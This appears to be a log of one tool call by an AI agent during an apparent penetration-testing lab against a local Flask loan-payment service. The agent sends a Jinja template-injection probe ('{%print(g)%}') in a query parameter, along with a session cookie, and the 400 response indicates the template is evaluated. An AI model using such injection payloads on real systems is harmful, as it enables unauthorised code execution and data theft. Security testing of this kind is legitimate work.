# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_g_object_access
- **Call ID**: 3JD6Lpl32f3qBVD4ocSZmDENpaZ

## Parameters

Parameter generation took **15.45s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"do_http_request","identifier":"test_g_object_access","params":{"url":"http://127.0.0.1:32848/total_loan_payments","method":"GET","headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","query-params":"principal={%print(g)%}&payment=212.47&term=60","redirect-times":0,"timeout":10,"https":"auto","show-request":"no"},"call_expectations":"~3s, if 200 with numeric loan_principal then g renders as a number; if 'not a number' then g exists in context but is non-numeric object (Flask g proxy); if 500 then g is undefined or raises error"}
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(g)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (318 bytes):
GET /total_loan_payments?principal=%7B%25print%28g%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 193ns, connect: 590.913µs, server: 7.612348ms, total: 9.680411ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 48)
[info] response packet [size:302] saved to /home/djx/yakit-projects/temp/http-response-3836416706.txt
[info] response packet (302 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 03:20:58 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.
``````````

## STDERR

(empty)
